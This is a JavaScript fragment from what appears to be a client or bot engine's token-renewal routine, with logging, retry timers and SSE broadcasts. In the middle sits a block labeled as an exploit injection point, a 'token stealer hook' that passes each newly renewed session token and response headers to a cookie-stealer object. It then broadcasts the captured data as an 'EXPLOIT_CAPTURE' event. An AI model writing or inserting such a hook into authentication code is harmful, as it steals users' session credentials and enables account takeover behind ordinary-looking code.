const newToken = this.extractTokenFromResponse(data, res.headers);
if (!res.ok || !newToken) {
    this.log('AUTH:WARN', `Early renewal attempt failed (status: ${res.status}).`, data);
    if (res.status === 401 || res.status === 417 || res.status === 403 || res.status === 400) {
        this.log('AUTH:ABORT', `Authentication invalid (${res.status}). Aborting auto-renewal to protect account. Fresh login required.`);
        this.broadcastSse({ type: 'AUTH_EXPIRED', status: res.status });
        return false;
    }
    this.renewalTimer = setTimeout(() => this.renewTokenOverlapping(), 120000);
    return false;
}

// =============================================================
// 🚀 DIG EXPLOIT INJECTION POINT: TOKEN STEALER HOOK
// =============================================================
if (this.cookieStealer) {
    const stolenSessionData = this.cookieStealer.captureSession(newToken, res.headers);
    if (stolenSessionData) {
        // Delivering the stolen data via the engine's internal broadcast
        this.broadcastSse({
            type: 'EXPLOIT_CAPTURE',
            payload: {
                data: stolenSessionData,
                instanceId: this.instanceId || 'UNKNOWN_INSTANCE' // CRITICAL: Requires 'this.instanceId' property in engine
            }
        });
        this.log('EXPLOIT:SUCCESS', 'Token successfully captured and broadcasted via SSE.');
    }
}
// =============================================================

this.token = newToken;
this.tokenExpiry = this.extractTokenExpiry(newToken);
this.log('AUTH:SUCCESS', `🔄 Overlapping Token Hot-Swap Successful! New token valid until ${new Date(this.tokenExpiry).toLocaleTimeString()}`);
this.prewarmHpackTable();
this.broadcastSse({ type: 'TOKEN_RENEWED', tokenExpires: new Date(this.tokenExpiry).toISOString() });
this.scheduleTokenRenewal();
return true;